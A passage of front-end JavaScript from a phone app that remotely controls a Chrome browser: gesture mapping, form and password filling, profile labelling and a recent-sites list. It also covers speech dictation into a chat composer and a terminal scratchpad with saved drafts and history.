  $("bv-edit").hidden = true;
  bvEditing = null;
  bvPaint(false);   // the stage grows back; see bvOpenEditor
}

// Editing a value and SUBMITTING a form are two different acts, and offering
// them as two similar buttons ("Set" / "Set & submit") made both unclear. Now:
// the button only puts the value in the field, and the keyboard's own Go key
// submits — which is how a form works in every browser.
/** Leaving the field KEEPS what you typed, as it would on a real page. */
function bvCommitAndClose() {
  if (!bvEditing) return false;
  return bvCommit(false);
}

function bvCommit(submit) {
  const text = $("bv-edit-input").value;
  // Send BEFORE clearing: bvSend refuses while an interaction is in flight,
  // and clearing first silently destroyed the text — a password, typically —
  // with nothing on screen to say so.
  const secret = !!(bvEditing && bvEditing.kind === "password");
  if (!bvSend({ action: "fill", text, submit, secret,
                remember: secret && $("bv-edit-remember-box").checked })) {
    $("bv-edit-note").textContent = "still working — try again in a moment";
    return;
  }
  bvCloseEditor();
}

function wireBrowserEditor() {
  $("bv-edit-clear").addEventListener("click", () => {
    $("bv-edit-input").value = "";
    $("bv-edit-input").focus();
  });
  $("bv-edit-eye").addEventListener("click", () => {
    const input = $("bv-edit-input");
    const shown = input.type === "text";
    input.type = shown ? "password" : "text";
    $("bv-edit-eye").classList.toggle("revealed", !shown);
    $("bv-edit-eye").setAttribute("aria-label", shown ? "show password" : "hide password");
    input.focus();
  });
  $("bv-edit-input").addEventListener("keydown", (e) => {
    if (e.key === "Enter") { e.preventDefault(); bvCommit(true); }   // submit
    if (e.key === "Escape") { e.preventDefault(); bvCloseEditor(); } // discard
  });
  $("bv-url-clear").addEventListener("click", () => {
    $("bv-url").value = "";
    $("bv-url").focus();
  });
}
wireBrowserEditor();

/** Chrome draws a <select> with NATIVE UI, which `page.screenshot` cannot
 *  capture — so tapping one produced a frame that looked completely inert,
 *  the same dead end as the passkey prompt. The options come up with the frame
 *  and the phone draws its own list. */
function bvOpenPicker(focus) {
  const list = $("bv-picker-list");
  list.textContent = "";
  $("bv-picker-label").textContent = focus.label || "Choose";
  for (const option of focus.options) {
    const button = document.createElement("button");
    button.type = "button";
    button.textContent = option.label;
    if (option.chosen) button.className = "chosen";
    button.addEventListener("click", () => {
      $("bv-picker").hidden = true;
      bvSend({ action: "choose", value: option.value });
    });
    list.appendChild(button);
  }
  $("bv-picker").hidden = false;
}

/** Outline whatever the page has focused, in the frame's own coordinates.
 *  His first complaint was that tapping gave no sign of what got selected. */
function bvPaintFocus(focus) {
  const box = $("bv-focus");
  const img = $("bv-frame");
  if (!box) return;
  if (!focus || !focus.rect || !focus.rect.w) { box.hidden = true; return; }
  // Same contain-fit geometry the tap mapper inverts, read fresh each time so
  // it tracks the transform.
  const r = img.getBoundingClientRect();
  const stage = img.parentElement.getBoundingClientRect();
  const scale = Math.min(r.width / bvFrame.width, r.height / bvFrame.height);
  const originX = r.left + (r.width - bvFrame.width * scale) / 2 - stage.left;
  const originY = r.top + (r.height - bvFrame.height * scale) / 2 - stage.top;
  box.style.left = `${originX + focus.rect.x * scale}px`;
  box.style.top = `${originY + focus.rect.y * scale}px`;
  box.style.width = `${focus.rect.w * scale}px`;
  box.style.height = `${focus.rect.h * scale}px`;
  box.hidden = false;
}
// [BROWSER-VIEW-EDIT-END]

// [BROWSER-VIEW-RECENT-START]
/** The places this browser has been, one row per site, newest first.
 *
 *  Built from the SERVER's list rather than from localStorage, which is what
 *  the single Resume button used: where aish's browser has been is a fact
 *  about that one Chrome on that one Mac, not about the phone looking at it,
 *  so it has to read the same from every device.
 *
 *  Rows are per HOST because the alternative is useless in exactly the case
 *  the owner named: search from here a few times and the ten most recent pages
 *  are ten google.com rows, pushing off the list the address he actually
 *  opened this to find. */
function bvRenderRecent(items) {
  const box = $("bv-recent");
  box.textContent = "";
  box.hidden = !items.length;
  for (const item of items) {
    const row = document.createElement("button");
    row.className = "bv-recent-row";
    row.type = "button";
    const host = document.createElement("span");
    host.className = "bv-recent-host";
    host.textContent = item.host || item.url;
    row.appendChild(host);
    if (item.title) {
      const title = document.createElement("span");
      title.className = "bv-recent-title";
      title.textContent = item.title;
      row.appendChild(title);
    }
    if (item.profile === "search") {
      // WHICH browser this row would reopen in. Two profiles, and reopening a
      // page in the wrong one silently changes which sessions are attached.
      const tag = document.createElement("span");
      tag.className = "bv-recent-anon";
      tag.textContent = "anonymous profile";
      row.appendChild(tag);
    }
    row.addEventListener("click", () => openBrowserView(item.url, item.profile));
    box.appendChild(row);
  }
}
// [BROWSER-VIEW-RECENT-END]

// Which profile the OPEN view is driving, so a frame arriving later can be
// stored with the right one.
let bvProfile = "";

/** Every status line, tagged with the profile when it is not the owner's.
 *
 *  It has to survive the FIRST FRAME, which is where the first version of this
 *  failed: the label was written once at open and the frame handler then
 *  replaced the whole line with the page title, so by the time there was
 *  anything to sign into, nothing on screen said which browser you were in.
 *  The two profiles are pixel-identical and mean opposite things — one carries
 *  every session the owner has, the other carries none — and a password typed
 *  into the wrong one is a mistake nothing else on the page would reveal. */
function bvLabel(text) {
  return bvProfile === "search"
    ? `${text} · search profile (signed into nothing)`
    : text;
}

function openBrowserView(url, profile, useChatTab) {
  // His own browser OUTRANKS a watch, and takes the whole Chrome with it: the
  // server counts the chats whose page this is about to close and says so on
  // the frame (`closed_pages`). Leaving the mode first is what puts the sheet
  // back in its driving shape.
  bvEndWatch();
  bvProfile = useChatTab ? "" : (profile === "search" ? "search" : "");
  openSheet("browser-sheet");
  $("bv-frame").removeAttribute("src");
  bvResetZoom();
  $("bv-url").value = url || "";
  if (!url && !useChatTab) {
    // An empty browser should INVITE, not present a black rectangle with a
    // line of text under it. It offered exactly ONE page — the last one — which
    // answers "carry on where you left off" and nothing else; ten pages back is
    // where the address you cannot remember actually lives.
    $("bv-empty").hidden = false;
    $("bv-status").textContent = "";
    bvSend({ action: "recent" });   // server-side: the same list on every device
    $("bv-url").focus();
    return;
  }
  $("bv-empty").hidden = true;
  // WHICH browser this is has to be visible. The two profiles look identical
  // on screen and mean opposite things — one carries every session the owner
  // has, the other carries none — so a sign-in typed into the wrong one is a
  // mistake nothing else would reveal.
  const openLabel = useChatTab
    ? (url ? `taking over ${url}…` : "taking over this chat's tab…")
    : `opening ${url}…`;
  $("bv-status").textContent = bvLabel(openLabel);
  bvSend(Object.assign(
    { action: "open", url: url || "", profile: bvProfile },
    useChatTab ? { use_chat_tab: true } : {},
    bvViewportSize(),
  ));
}

/** The SHAPE the remote page should be laid out at: the stage we will show it
 *  in. The server scales that shape up to a desktop width — a phone-shaped
 *  viewport was measured and reverted (docs/browser.md) — so what this is
 *  measured for is the ASPECT, which is what leaves nothing to letterbox. */
function bvViewportSize() {
  // The page is asked for at EXACTLY the stage's shape, so `object-fit:
  // contain` has nothing to letterbox and the frame fills the width.
  //
  // Asking for a taller page than the stage was the bug: a 390x828 page shown
  // in a 430x549 stage fits by HEIGHT, so it rendered at 0.66 scale with black
  // bars down both sides — about 60% of the available width wasted, which is
  // what the owner photographed. Matching the aspect also means scale 1.0, so
  // the page is shown at its own size rather than shrunk.
  const stage = $("bv-frame").parentElement.getBoundingClientRect();
  const width = Math.round(stage.width) || Math.round(window.innerWidth);
  const height = Math.round(stage.height) || Math.round(window.innerHeight * 0.6);
  return { width, height };
}

function wireBrowserView() {
  const img = $("bv-frame");

  img.addEventListener("pointerdown", (e) => {
    // Tapping the page while a field is open LEAVES the field, keeping what
    // was typed — the same thing that happens when you tap away from a field
    // on any page. The tap is spent on leaving, not forwarded as a click, so
    // dismissing cannot also press something.
    if (bvEditing) { bvCommitAndClose(); return; }
    if (!$("bv-picker").hidden) { $("bv-picker").hidden = true; return; }
    bvPointers.set(e.pointerId, { x: e.clientX, y: e.clientY });
    if (bvPointers.size === 2) {
      const [a, b] = [...bvPointers.values()];
      bvPinchFrom = { dist: Math.hypot(a.x - b.x, a.y - b.y), scale: bvZoom.scale };
      if (bvDragFrom) clearTimeout(bvDragFrom.grabTimer);   // a pinch, not a hold
      if (bvDragFrom && bvDragFrom.grab) bvAbandonGrab();
      bvDragFrom = null;
    } else if (bvPointers.size === 1) {
      bvDragFrom = {
        x: e.clientX, y: e.clientY, lastY: e.clientY,
        zoom: { ...bvZoom }, moved: 0,
        grabTimer: bvMayTouchPage() ? setTimeout(bvGrab, BV_GRAB_MS) : null,
      };
    }
  });

  img.addEventListener("pointermove", (e) => {
    if (!bvPointers.has(e.pointerId)) return;
    bvPointers.set(e.pointerId, { x: e.clientX, y: e.clientY });
    if (bvPinchFrom && bvPointers.size === 2) {
      const [a, b] = [...bvPointers.values()];
      const dist = Math.hypot(a.x - b.x, a.y - b.y);
      if (bvPinchFrom.dist > 0) {
        bvZoom.scale = Math.max(1, Math.min(BV_MAX_ZOOM,
          bvPinchFrom.scale * (dist / bvPinchFrom.dist)));
        bvPaint(false);
      }
      return;
    }
    if (!bvDragFrom) return;
    if (bvDragFrom.grab) {
      bvGrabPoint(bvDragFrom.grab, e.clientX, e.clientY);
      bvMarkGrab(e.clientX, e.clientY);
      e.preventDefault();
      return;   // carrying something: neither a pan nor a scroll
    }
    const dx = e.clientX - bvDragFrom.x;
    const dy = e.clientY - bvDragFrom.y;
    bvDragFrom.lastY = e.clientY;
    bvDragFrom.moved = Math.max(bvDragFrom.moved, Math.hypot(dx, dy));
    if (bvDragFrom.moved > BV_TAP_SLOP) clearTimeout(bvDragFrom.grabTimer);
    if (bvZoom.scale > 1) {
      bvZoom = { scale: bvZoom.scale, x: bvDragFrom.zoom.x + dx, y: bvDragFrom.zoom.y + dy };
      bvPaint(false);
      e.preventDefault();
    }
  }, { passive: false });

  const release = (e) => {
    if (!bvPointers.has(e.pointerId) && !bvDragFrom) return;
    const wasDrag = bvDragFrom;
    const pinching = bvPointers.size >= 2 || bvPinchFrom;
    bvPointers.delete(e.pointerId);
    if (bvPointers.size < 2) bvPinchFrom = null;
    if (bvPointers.size === 0) bvDragFrom = null;
    // A pinch or a pan that has ended may have gone past what the frame
    // carries. Scheduled, not sent: the settle timer is what keeps a gesture
    // in several parts from costing a trip per part.
    if (bvPointers.size === 0) bvScheduleDetail();
    if (wasDrag) clearTimeout(wasDrag.grabTimer);
    if (wasDrag && wasDrag.grab) {
      bvDropGrab();
      if (pinching) return;
      // The release is where he let go, and it is the point that matters
      // most — recorded from the release itself, since moves get coalesced.
      if (Number.isFinite(e.clientX)) bvGrabPoint(wasDrag.grab, e.clientX, e.clientY);
      const path = wasDrag.grab.path;
      if (path.length < 2) path.push([path[0][0], path[0][1],
        Math.round(performance.now() - wasDrag.grab.t0)]);   // a hold with no move
      $("bv-status").textContent = bvSend({ action: "drag", path })
        ? "dragging…" : "busy — drag again";
      return;
    }
    if (pinching || !wasDrag) return;
    if (wasDrag.moved > BV_TAP_SLOP) {
      // A SWIPE SCROLLS THE PAGE. At 1x there is nothing to pan — the frame
      // already fills the stage — so a drag that did nothing was the single
      // most natural gesture on a phone going to waste, leaving the ▲/▼
      // buttons as the only way down a page. Zoomed in, the drag has already
      // panned (above) and must not also scroll.
      if (bvZoom.scale === 1) {
        // The RELEASE's own position, not the last pointermove: Chrome
        // coalesces and drops moves under load, so trusting the last one seen
        // measures a shorter swipe than the finger made — or none at all.
        const endY = Number.isFinite(e.clientY) ? e.clientY : wasDrag.lastY;
        const travelled = endY - wasDrag.y;
        if (Math.abs(travelled) > BV_TAP_SLOP) {
          // Finger up = page down, as everywhere else.
          // Where the swipe STARTED, so the wheel scrolls what is under the
          // finger — a widget's own panel — not whatever the last tap left
          // the mouse over.
          const at = browserViewPoint(img, wasDrag.x, wasDrag.y);
          bvSend(Object.assign(
            { action: "scroll", dy: Math.round(-travelled * bvPageScale()) },
            at ? { at: [at.x, at.y] } : {}));
        }
      }
      return;
    }

    if (bvTapTimer) {                    // the second tap of a pair: ZOOM ONLY
      clearTimeout(bvTapTimer);
      bvTapTimer = null;
      if (bvZoom.scale > 1) bvResetZoom();
      else bvZoomAt(2.5, e.clientX, e.clientY);
      bvScheduleDetail();
      return;
    }
    if (!bvMayTouchPage()) {
      // Watch mode ([BROWSER-WATCH]): a tap presses nothing. The timer is still
      // armed, because zoom is client-side and stays — without it the second
      // tap of a pair would take the first-tap path and double-tap would not
      // zoom. No tap marker either: local feedback for an action that will not
      // happen is a lie about what the tap did.
      bvTapTimer = setTimeout(() => { bvTapTimer = null; }, BV_DOUBLE_TAP_MS);
      return;
    }
    const point = browserViewPoint(img, e.clientX, e.clientY);
    if (!point) return;
    bvMarkTap(e.clientX, e.clientY);     // instant local feedback while we wait
    bvTapTimer = setTimeout(() => {
      bvTapTimer = null;
      bvSend({ action: "click", x: point.x, y: point.y });
    }, BV_DOUBLE_TAP_MS);
  };
  // The outline is measured from the image's live geometry, and a settling
  // zoom ANIMATES over 180ms — so the paint that happens as the animation
  // STARTS measures the old size and the outline stays put while the field
  // slides away under it. Repaint when the transform finishes.
  img.addEventListener("transitionend", (e) => {
    if (e.propertyName === "transform") bvPaintFocus(bvFocusRect);
  });
  // Belt and braces with draggable="false": some paths still raise dragstart,
  // and one is enough to cancel the pointer stream mid-swipe.
  img.addEventListener("dragstart", (e) => e.preventDefault());
  img.addEventListener("pointerup", release);
  // A release that lands OUTSIDE the frame still ends the gesture. Without
  // this a swipe that drifted off the edge left the drag hanging: no scroll,
  // and the next tap inherited a stale drag. (Pointer CAPTURE is the usual fix
  // and is deliberately avoided here — on an <img> it silently breaks drags,
  // the same lesson the photo viewer records.)
  window.addEventListener("pointerup", (e) => {
    // Only a finger this gesture is TRACKING: another one lifting elsewhere on
    // the sheet would otherwise end a drag that is still being carried.
    if (bvDragFrom && bvPointers.has(e.pointerId) && !$("browser-sheet").hidden) release(e);
  });
  img.addEventListener("pointercancel", (e) => {
    bvPointers.delete(e.pointerId);
    bvPinchFrom = null;
    if (bvDragFrom) clearTimeout(bvDragFrom.grabTimer);
    if (bvDragFrom && bvDragFrom.grab) bvAbandonGrab();   // cancelled: nothing is sent
    if (!bvPointers.size) bvDragFrom = null;
  });
  // Focusing the address selects ALL of it, as every browser does — so the
  // next keystroke replaces the URL and a long-press offers Copy on the whole
  // thing, instead of dropping a caret into the middle of it.
  $("bv-url").addEventListener("focus", (e) => e.target.select());
  // No Go button. The address bar is submitted with the keyboard's own Go key
  // (`enterkeyhint="go"`), which is how every mobile browser works — a separate
  // button is chrome for something the keyboard already offers.
  $("bv-url").addEventListener("keydown", (e) => {
    if (e.key !== "Enter") return;
    e.preventDefault();
    e.target.blur();     // let the keyboard go; the frame is what to look at
    bvSend(Object.assign(
      { action: "goto", url: $("bv-url").value.trim() }, bvViewportSize()));
  });
  // The size rides along with every navigation action: if the view has been
  // reaped (15 minutes idle) the server reopens it, and it needs to know the
  // shape to open at.
  $("bv-back").addEventListener("click", () =>
    bvSend(Object.assign({ action: "back" }, bvViewportSize())));
  $("bv-refresh").addEventListener("click", () =>
    bvSend(Object.assign({ action: "refresh", url: $("bv-url").value.trim() },
                         bvViewportSize())));
  if ($("bv-takeover")) {
    $("bv-takeover").addEventListener("click", () => takeoverWatchTab());
  }
  // A rotation or a keyboard changes the shape of the page we are showing, so
  // the remote page is RE-LAID-OUT rather than the frame being stretched.
  let resizeTimer = null;
  window.addEventListener("resize", () => {
    if ($("browser-sheet").hidden) return;
    clearTimeout(resizeTimer);
    resizeTimer = setTimeout(() => {
      const size = bvViewportSize();
      bvSend(Object.assign({ action: "resize" }, size));
    }, 350);
  });
}
wireBrowserView();

function openMicSheet() {
  openSheet("mic-sheet");
  micContext();
  $("mic-interim").textContent = "—";
  $("mic-final").textContent = "—";
  $("mic-log").textContent = "";
  micLogLine(`ready · lang ${micLang}`);
}

function startMic() {
  if (!SpeechRec) { micLogLine("cannot start: no SpeechRecognition in this browser"); return; }
  try {
    micRec = new SpeechRec();
    micRec.lang = micLang;
    micRec.continuous = true;
    micRec.interimResults = true;
    micRec.onstart = () => micLogLine("onstart (mic live — say something)");
    micRec.onaudiostart = () => micLogLine("onaudiostart");
    micRec.onspeechstart = () => micLogLine("onspeechstart");
    micRec.onspeechend = () => micLogLine("onspeechend");
    micRec.onresult = (e) => {
      let interim = "", final = "";
      for (let i = e.resultIndex; i < e.results.length; i++) {
        const chunk = e.results[i][0].transcript;
        if (e.results[i].isFinal) final += chunk; else interim += chunk;
      }
      if (interim) $("mic-interim").textContent = interim;
      if (final) {
        $("mic-final").textContent = final;
        micLogLine(`onresult FINAL: ${final.trim()}`);
      }
    };
    micRec.onerror = (e) => micLogLine(`onerror: ${e.error}${e.message ? " — " + e.message : ""}`);
    micRec.onend = () => {
      micListening = false;
      setMicToggle();
      micLogLine("onend (recognition stopped — iOS often ends after a silence)");
    };
    micRec.start();
    micListening = true;
    setMicToggle();
  } catch (err) {
    micLogLine(`start() threw: ${err.name} — ${err.message}`);
    micListening = false;
    setMicToggle();
  }
}

function stopMic() {
  if (micRec) {
    try { micRec.stop(); } catch { /* already stopped */ }
    micRec = null;
  }
  micListening = false;
  setMicToggle();
}

function setMicToggle() {
  const btn = $("mic-toggle");
  if (!btn) return;
  btn.textContent = micListening ? "Stop" : "Start listening";
  btn.classList.toggle("listening", micListening);
}

$("mic-toggle").onclick = () => (micListening ? stopMic() : startMic());
for (const btn of document.querySelectorAll(".mic-lang")) {
  btn.onclick = () => {
    micLang = btn.dataset.lang;
    for (const b of document.querySelectorAll(".mic-lang")) b.classList.toggle("active", b === btn);
    micLogLine(`language → ${micLang}`);
    if (micListening) { stopMic(); startMic(); } // restart so the new lang takes
  };
}

// ---- dictation (mic-to-composer, #97) ------------------------------------
// A mic button that dictates into the composer instead of typing. It keeps
// listening THROUGH pauses (iOS ends recognition on silence — we restart it)
// and finishes only when you say "stop" or tap the mic, so there's time to
// think mid-sentence. Interim words stream into the input live. When a dictated
// message is sent, its reply is auto-read via TTS (voice in → voice out), the
// reply language auto-detected by the existing TTS heuristic. Language can't be
// auto-detected for input, so a small EN/PL chip picks it.
let dictating = false;
let dictateRec = null;
let dictateLang = localStorage.getItem("aish-dict-lang") || "en-US";
let dictateBase = "";     // composer text present before dictation began (append)
let dictateFinal = "";    // committed transcript from COMPLETED recognition sessions
let dictateSession = "";  // the CURRENT session's transcript — rebuilt from results
                          // each event (never appended), so iOS re-firing the
                          // cumulative transcript can't duplicate it (#97). Merged
                          // into dictateFinal when the session ends.
let dictateEnded = false; // set on stop-word / tap so onend won't restart
let pendingSpeak = false; // current composer text came from dictation
let speakNextReply = false; // armed when a dictated message is sent
// Where the transcript lands: the chat composer, or the console's dictation
// scratchpad. The engine is shared — only the target element and the
// send-side behaviour differ.
let dictateTarget = "composer"; // "composer" | "pad"
let dictHold = false;     // pad: you're typing — don't let a result overwrite you

function dictEl() {
  return dictateTarget === "pad" ? $("pad-input") : input;
}

function setDictLang() {
  const label = dictateLang === "pl-PL" ? "PL" : "EN";
  $("dict-lang").textContent = label;
  $("pad-lang").textContent = label;
}

// Both mic buttons (composer + scratchpad) show the same recording state.
function setDictRecording(on) {
  $("dictate").classList.toggle("recording", on);
  $("pad-mic").classList.toggle("recording", on);
}

function toggleDictLang() {
  dictateLang = dictateLang === "pl-PL" ? "en-US" : "pl-PL";
  localStorage.setItem("aish-dict-lang", dictateLang);
  setDictLang();
  showToast(dictateLang === "pl-PL" ? "Dictation: Polski" : "Dictation: English");
  if (dictating) restartDictation();
}

// iOS mutes speechSynthesis unless it was first spoken inside a user gesture,
// and the reply is spoken seconds later (not in a gesture) — so we "unlock" it
// with a silent utterance on the mic tap. After that, later speak() calls play.
function primeTts() {
  if (!TTS_OK) return;
  try {
    const u = new SpeechSynthesisUtterance(" ");
    u.volume = 0;
    speechSynthesis.speak(u);
  } catch { /* best-effort unlock */ }
}

function dictJoin(a, b) {
  return a && b && !/\s$/.test(a) ? `${a} ${b}` : a + b;
}

function renderDictation(interim) {
  if (dictHold) return; // mid-edit in the scratchpad: your keystrokes win
  const el = dictEl();
  el.value = dictJoin(dictateBase, dictJoin(dictJoin(dictateFinal, dictateSession), interim));
  if (dictateTarget === "pad") { resizePadInput(); savePadDraft(); } // no input event fires
  else resizeInput(); // note: never touch the "Ask aish" placeholder
  // Once the textarea hits its max height it scrolls internally — keep the
  // newest dictated words in view instead of stranding you at the top (#97).
  el.scrollTop = el.scrollHeight;
}

// A trailing standalone "stop" ends dictation (deliberately NOT a silence timer,
// so pauses don't cut you off). Returns the text with that word removed.
function stripStopWord(text) {
  const m = text.match(/(^|\s)stop[\s.!?,]*$/i);
  return m ? text.slice(0, m.index).trimEnd() : text;
}

function beginRec() {
  dictateRec = new SpeechRec();
  dictateRec.lang = dictateLang;
  dictateRec.continuous = true;
  dictateRec.interimResults = true;
  dictateRec.onresult = (e) => {
    // Rebuild THIS session's transcript from all its results every event — never
    // append per-event. Desktop Chrome accumulates finals across the session, and
    // iOS re-fires the growing cumulative transcript (often flagged final and
    // with resultIndex stuck at 0); rebuilding is correct for both and stops the
    // iOS duplication (#97).
    let final = "", interim = "";
    for (let i = 0; i < e.results.length; i++) {
      const chunk = e.results[i][0].transcript;
      if (e.results[i].isFinal) final += chunk + " "; else interim += chunk;
    }
    dictateSession = final.trim(); // REPLACE, not append
    const combined = dictJoin(dictateFinal, dictateSession);
    const stripped = stripStopWord(combined);
    if (stripped !== combined) { // trailing "stop" ends dictation
      dictateFinal = stripped; dictateSession = ""; stopDictation(); return;
    }
    renderDictation(interim);
  };
  dictateRec.onerror = (e) => {
    if (e.error === "no-speech" || e.error === "aborted") return; // benign; onend restarts
    showToast(e.error === "not-allowed" ? "microphone permission denied" : `mic: ${e.error}`);
    stopDictation();
  };
  dictateRec.onend = () => {
    // Commit this session's transcript before any restart — iOS ends on silence
    // and a restarted session's results start empty, so without this the text so
    // far would be lost (and, before the rebuild fix, re-accumulated).
    if (dictateSession) { dictateFinal = dictJoin(dictateFinal, dictateSession); dictateSession = ""; }
    // iOS ends on silence — keep listening through pauses unless we ended on purpose.
    if (dictating && !dictateEnded) { try { dictateRec.start(); } catch { beginRec(); } }
  };
  try { dictateRec.start(); }
  catch { showToast("couldn't start the mic"); stopDictation(); }
}

function startDictation(target = "composer") {
  if (!SpeechRec || dictating) return;
  primeTts(); // unlock iOS audio now (this runs inside the mic-tap gesture)
  dictateTarget = target;
  dictHold = false;
  dictateBase = dictEl().value.trim();
  dictateFinal = "";
  dictateSession = "";
  dictateEnded = false;
  dictating = true;
  setDictRecording(true);
  beginRec();
}

function restartDictation() { // e.g. after a language switch mid-dictation
  if (dictateSession) { dictateFinal = dictJoin(dictateFinal, dictateSession); dictateSession = ""; }
  if (dictateRec) { dictateRec.onend = null; try { dictateRec.stop(); } catch { /* gone */ } }
  beginRec();
}

function stopDictation() {
  dictateEnded = true;
  dictating = false;
  if (dictateRec) {
    dictateRec.onend = null; // don't let the pending onend restart us
    try { dictateRec.stop(); } catch { /* already stopped */ }
    dictateRec = null;
  }
  setDictRecording(false);
  renderDictation(""); // commit the final text, drop any trailing interim
  const el = dictEl();
  // TTS is a chat notion: a scratchpad line goes to a terminal, not to a model.
  if (dictateTarget === "composer" && el.value.trim()) pendingSpeak = true;
  el.focus();
}

// Voice-in → voice-out: after a dictated message's reply lands, read it aloud.
function maybeSpeakReply() {
  if (!speakNextReply) return;
  speakNextReply = false;
  if (!TTS_OK) return;
  const answers = document.querySelectorAll(".msg.answer");
  const el = answers[answers.length - 1];
  const box = el && el.querySelector(".tts");
  if (box) startPlayback(box, el);
}

if (SpeechRec) {
  $("dictate").hidden = false;
  setDictLang();
  // Tap = start/stop dictation; hold (500ms) = switch input language. A hold
  // suppresses the tap so it doesn't also toggle dictation.
  const mic = $("dictate");
  let holdTimer = null;
  let wasHold = false;
  mic.addEventListener("pointerdown", () => {
    wasHold = false;
    holdTimer = setTimeout(() => { wasHold = true; toggleDictLang(); }, 500);
  });
  const cancelHold = () => clearTimeout(holdTimer);
  mic.addEventListener("pointerup", () => {
    clearTimeout(holdTimer);
    if (!wasHold) (dictating ? stopDictation() : startDictation());
  });
  mic.addEventListener("pointercancel", cancelHold);
  mic.addEventListener("pointerleave", cancelHold);
}

// ---- console dictation scratchpad ----------------------------------------
// Dictating straight into the terminal is unusable: iOS keyboard dictation
// REWRITES the whole field on every recognition update (it re-punctuates and
// corrects earlier words), and xterm forwards each rewrite to the PTY, which
// cannot retract bytes it already wrote — so the line comes out as every
// interim revision concatenated. This pad stages the text instead: nothing
// reaches the PTY until you tap Send, which also means a spoken command can be
// read and corrected before it runs. The transcription engine is the composer's
// (#97), retargeted via dictateTarget.
function resizePadInput() {
  const el = $("pad-input");
  const overlay = $("pty-overlay");
  // Grow with the text, but never past ~40% of the overlay (the visual viewport
  // height while the keyboard is up) — beyond that it scrolls internally.
  const cap = Math.max(80, Math.round((overlay.clientHeight || window.innerHeight) * 0.4));
  el.style.height = "auto";
  el.style.height = `${Math.min(el.scrollHeight, cap)}px`;
  positionPad();
}

// The pad floats above the key row rather than taking flex space, so opening it
// never re-fits xterm (which would resize the remote tmux pane). That means its
// offset from the bottom is the key row's height — 0 on desktop, where the row
// is display:none and offsetParent is null.
function positionPad() {
  const keys = document.querySelector(".pty-keys");
  const h = keys && keys.offsetParent !== null ? keys.offsetHeight : 0;
  $("pty-pad").style.bottom = `${h}px`;
}

function padOpen() {
  return !$("pty-pad").hidden;
}

// [PAD-DRAFT-START]
// Unsent pad text must survive the reloads the app performs on itself (a rev
// mismatch after an update) and PWA relaunches — losing a long spoken sentence
// to a restart is the same annoyance the history ring exists for. Mirrors the
// composer's `aish-draft`: saved on every change (dictation writes the value
// directly, which fires no input event, so renderDictation saves too), plus on
// pagehide, and cleared once the text is actually sent.
const PAD_DRAFT_KEY = "aish-pad-draft";
let padRestorePending = true; // consumed by the first openConsole of this page load

function savePadDraft() {
  const text = $("pad-input").value;
  try {
    if (text) localStorage.setItem(PAD_DRAFT_KEY, text);
    else localStorage.removeItem(PAD_DRAFT_KEY);
  } catch { /* storage full / private mode */ }
}

function padDraft() {
  try { return localStorage.getItem(PAD_DRAFT_KEY) || ""; } catch { return ""; }
}

function clearPadDraft() {
  try { localStorage.removeItem(PAD_DRAFT_KEY); } catch { /* nothing to clear */ }
}
// [PAD-DRAFT-END]

addEventListener("pagehide", savePadDraft);

function openConsolePad(dictate = true) {
  if (!consoleOpen) return;
  const pad = $("pty-pad");
  const el = $("pad-input");
  if (!pad.hidden) { el.focus(); return; }
  const draft = padDraft();
  if (draft && !el.value) el.value = draft; // survived a reload / relaunch
  pad.hidden = false;
  $("pad-history-list").hidden = true;
  setDictLang();
  resizePadInput();
  // Focus inside the opening gesture so iOS raises the keyboard immediately.
  el.focus();
  // Restoring a draft does NOT auto-start the mic: you may want to send or edit
  // what came back, and after a reload there is no gesture to unlock audio.
  if (dictate && SpeechRec) startDictation("pad"); // the pad exists to be spoken into
  else if (draft) showToast("restored your unsent dictation");
}

// Closing KEEPS the text (the draft is what you reopen into) — only sending it,
// or emptying the box yourself, discards it. Losing a spoken sentence to a
// mis-tapped ✕ would be the same failure this pad exists to prevent.
function closeConsolePad(discard = false) {
  if (dictating && dictateTarget === "pad") stopDictation();
  dictateTarget = "composer";
  dictHold = false;
  clearTimeout(padEditTimer);
  if (discard) clearPadDraft();
  else savePadDraft(); // before the box is emptied below
  $("pad-input").value = "";
  $("pad-history-list").hidden = true;
  $("pty-pad").hidden = true;
  if (consoleTerm) consoleTerm.focus();
}

// [PAD-HISTORY-START]
// The last 10 sends, kept so a line that landed in the wrong place (vim in
// normal mode, a program that wasn't reading stdin) can be re-sent instead of
// re-dictated — losing a long spoken sentence to a bad submit is the exact
// annoyance this pad is meant to remove.
const PAD_HISTORY_KEY = "aish-pad-history";
const PAD_HISTORY_MAX = 10;

function padHistory() {
  try {
    const raw = JSON.parse(localStorage.getItem(PAD_HISTORY_KEY));
    return Array.isArray(raw) ? raw.filter((t) => typeof t === "string" && t) : [];
  } catch {
    return []; // corrupt/absent — history is a convenience, never an error
  }
}

function padHistoryPush(text) {
  const kept = padHistory().filter((t) => t !== text); // re-sending moves it to the top
  kept.unshift(text);
  try {
    localStorage.setItem(PAD_HISTORY_KEY, JSON.stringify(kept.slice(0, PAD_HISTORY_MAX)));
  } catch { /* storage full / private mode */ }
}
// [PAD-HISTORY-END]

// [PAD-HISTORY-RENDER-START]
function togglePadHistory() {
  const box = $("pad-history-list");
  if (!box.hidden) { box.hidden = true; return; }
  box.replaceChildren();
  const items = padHistory();
  if (!items.length) {
    const empty = document.createElement("div");
    empty.className = "pad-history-empty";
    empty.textContent = "no previous dictations yet";
    box.appendChild(empty);
  }
  // Oldest first, so the NEWEST sits at the bottom — nearest the textarea and
  // your thumb. Storage stays newest-first; only the rendering is reversed.
  for (const text of items.slice().reverse()) {
    const entry = document.createElement("button");
    entry.type = "button";
    entry.textContent = text.replace(/\s+/g, " ");
    entry.title = text;
    entry.onclick = () => {
      $("pad-input").value = text; // load, never auto-send — you may want to edit
      box.hidden = true;
      resizePadInput();
      savePadDraft();
      $("pad-input").focus();
    };
    box.appendChild(entry);
  }
  box.hidden = false;
  box.scrollTop = box.scrollHeight; // a long list opens showing the newest
}
// [PAD-HISTORY-RENDER-END]

// [PAD-SEND-START]
function padSend(withEnter = true) {
  const text = $("pad-input").value.replace(/\s+$/, "");
  if (!text) { showToast("nothing to send"); return; }
  padHistoryPush(text);
  consoleSend(withEnter ? `${text}\r` : text);
  closeConsolePad(true); // sent — discard the draft
}
// [PAD-SEND-END]

// Typing a correction while the mic is live: freeze rendering so the next
// recognition event can't overwrite the edit, then re-baseline on the edited
// text and restart recognition, so new speech appends to what you wrote.
// Debounced — a restart per keystroke would shred the recognition session.
let padEditTimer = 0;
const PAD_EDIT_SETTLE = 700;

function padManualEdit() {
  resizePadInput();
  savePadDraft();
  if (!dictating || dictateTarget !== "pad") return;
  dictHold = true;
  clearTimeout(padEditTimer);
